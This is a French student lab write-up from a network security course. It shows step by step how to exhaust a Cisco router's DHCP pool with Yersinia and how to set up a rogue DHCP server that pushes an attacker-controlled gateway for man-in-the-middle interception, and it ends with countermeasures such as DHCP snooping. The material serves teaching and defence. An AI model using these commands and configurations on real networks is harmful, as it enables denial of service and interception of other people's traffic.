# DHCP Flooding
## Laboratoire de Sécurité Réseau

**Auteur :** Dierickx Simon  
**Formation :** BAC 3 - EPHEC Louvain-La-Neuve  
**Date :** 20 novembre 2025

---

## Objectif de l'attaque

L'attaque par **DHCP Flooding** vise à saturer le serveur DHCP légitime (R1) en l'inondant de fausses requêtes d'attribution d'adresses IP. 

Une fois que le serveur légitime n'a plus d'adresses disponibles dans son pool, le serveur malveillant (Rogue DHCP) prend le relais et distribue aux clients une configuration réseau corrompue, notamment une **fausse passerelle par défaut**, permettant à l'attaquant d'intercepter tout le trafic réseau.

---

## Problématique de sécurité

La vulnérabilité exploitée repose sur deux faiblesses principales :

- **Limitation des ressources** : Le nombre d'adresses IP disponibles dans un pool DHCP est fini
- **Absence d'authentification** : Le serveur DHCP ne vérifie pas l'identité des demandeurs

Un attaquant peut ainsi épuiser l'intégralité du pool d'adresses en quelques secondes seulement, rendant le service DHCP légitime inopérant.

---

## Infrastructure de test

L'infrastructure comprend :

- **R1** : Routeur avec serveur DHCP légitime
- **ROGUE-01** : Routeur avec serveur DHCP malveillant
- **RED-01** : Machine attaquante
- **IT-01** : Machine cliente (victime)
- **Réseau** : 10.1.0.0/24

![Infrastructure](https://github.com/user-attachments/assets/d98e92ab-ca1f-46d3-9580-0081dca91736)

> *Schéma tiré du cours de Sécurité de Laurent Schalkwijk (2025)*

---

## 1. Configuration du serveur DHCP légitime

### Étape 1 : Configurer le pool DHCP sur R1

```cisco
en
conf t
ip dhcp pool LAN_POOL
 network 10.1.0.0 255.255.255.0
 dns-server 1.1.1.1
 default-router 10.1.0.254
 exit

ip dhcp excluded-address 10.1.0.1 10.1.0.50
ip dhcp excluded-address 10.1.0.100 10.1.0.254

end
write memory
```

**Plage d'adresses disponibles** : 10.1.0.51 à 10.1.0.99 (49 adresses)

### Étape 2 : Tester le fonctionnement

Sur la machine cliente **IT-01**, configurer l'interface en mode DHCP :

![Configuration IT-01](https://github.com/user-attachments/assets/4eb542be-ad43-47fd-be5e-615909cda106)

Puis demander une adresse :

```bash
udhcpc -i eth0
ip addr show eth0
```

![Résultat IP](https://github.com/user-attachments/assets/8e1083d3-aaf1-4ad9-a2fc-91988c0bfe7f)

**Résultat attendu** : IT-01 obtient une adresse IP dans la plage définie

### Étape 3 : Vérifier l'attribution côté serveur

Sur **R1** :

```cisco
show ip dhcp binding
```

![DHCP Binding R1](https://github.com/user-attachments/assets/621903fd-3a09-4781-a8b9-ab2da4a5af11)

Cette commande affiche les baux DHCP actifs avec les associations MAC/IP.

---

## 2. Exécution de l'attaque

### Méthode 1 : Interface graphique Yersinia

Sur la machine attaquante **RED-01** :

```bash
yersinia -I
```

Vous devriez avoir cette interface :

![Yersinia Interface](https://github.com/user-attachments/assets/35be841c-36ec-4079-8de3-bb2c94298f66)

Appuyer sur la touche **F2** pour passer en mode DHCP (actuellement en mode STP)

Une fois en mode DHCP, appuyez sur **x** pour ouvrir le menu d'attaques :

![Menu Yersinia](https://github.com/user-attachments/assets/a3f5aee8-0d85-4046-853a-e474751cb740)

**Procédure** :

1. Appuyer sur **F2** pour passer en mode DHCP
2. Appuyer sur **x** pour ouvrir le menu d'attaques
3. Sélectionner "**sending discover packet**" avec les flèches
4. Appuyer sur **ENTER** pour lancer l'attaque
5. Laisser tourner pendant **5-10 secondes**
6. Appuyer sur **q** pour arrêter l'attaque

### Méthode 2 : Ligne de commande

Vous pouvez également lancer l'attaque en ligne de commande :

![Commande Yersinia](https://github.com/user-attachments/assets/b5d2e2ee-7232-46d0-b1b9-fc4bb6887a5f)

```bash
yersinia dhcp -attack 1 -interface eth0
```

![Attaque terminée](https://github.com/user-attachments/assets/3dd62ea0-8956-433a-931c-a6519bdab2e5)

### Vérification de l'attaque

Sur **R1**, vérifier l'épuisement du pool :

```cisco
show ip dhcp binding
```

![Liste DHCP Binding](https://github.com/user-attachments/assets/6eb390e4-35e4-473d-8990-7cd5f46b5770)

**Résultat** : Une longue liste d'adresses attribuées à des adresses MAC aléatoires générées par Yersinia. Le pool DHCP est maintenant saturé.

---

## 3. Configuration du serveur ROGUE

L'objectif est de configurer **ROGUE-01** pour qu'il distribue des adresses IP avec une passerelle par défaut malveillante (10.1.0.100 - RED-01) au lieu de la passerelle légitime (10.1.0.254 - R1).

### Configuration de ROGUE-01

```cisco
conf t
hostname ROGUE-01
ip domain-name formation.lab

int f0/0
 ip add 10.1.0.253 255.255.255.0
 no shut
 exit

ip route 0.0.0.0 0.0.0.0 10.1.0.254

ip dhcp pool ROGUE_POOL
 network 10.1.0.0 255.255.255.0
 dns-server 1.1.1.1
 default-router 10.1.0.100
 exit

ip dhcp excluded-address 10.1.0.1 10.1.0.100
ip dhcp excluded-address 10.1.0.151 10.1.0.255

end
write memory
```

**Remarque importante** : La passerelle par défaut est configurée sur **10.1.0.100** (adresse de l'attaquant) et non sur 10.1.0.254.

### Test d'empoisonnement du client

Sur **IT-01**, renouveler le bail DHCP :

```bash
killall udhcpc
udhcpc -i eth0
```

![Client empoisonné](https://github.com/user-attachments/assets/a7da3373-2f48-4907-bb25-859c70a4b868)

**Résultat** : IT-01 obtient maintenant une adresse du serveur ROGUE avec la fausse passerelle.

### Vérification côté ROGUE

Sur **ROGUE-01** :

```cisco
show ip dhcp binding
```

![DHCP Binding ROGUE](https://github.com/user-attachments/assets/a46bce41-99cf-42f1-8ce7-86eaf1c43adb)

Cette commande confirme que ROGUE-01 a attribué une adresse à IT-01.

### Impact

Tout le trafic réseau d'IT-01 destiné à Internet passe maintenant par **RED-01** (10.1.0.100), permettant à l'attaquant de :

- Intercepter les communications (attaque Man-in-the-Middle)
- Analyser le trafic non chiffré
- Modifier les données en transit
- Rediriger vers des sites malveillants

---

## Conclusion

Cette attaque démontre la vulnérabilité des réseaux ne disposant pas de mécanismes de sécurité DHCP appropriés. 

### Contre-mesures recommandées

- **DHCP Snooping** : Fonctionnalité des switches permettant de filtrer les serveurs DHCP non autorisés
- **Port Security** : Limitation du nombre d'adresses MAC par port
- **DAI (Dynamic ARP Inspection)** : Protection contre l'empoisonnement ARP
- **802.1X** : Authentification réseau au niveau du port

### Références

Cours de Sécurité - Laurent Schalkwijk, EPHEC (2025)

---

**Document réalisé dans le cadre du cours de Sécurité Réseau - EPHEC Louvain-La-Neuve**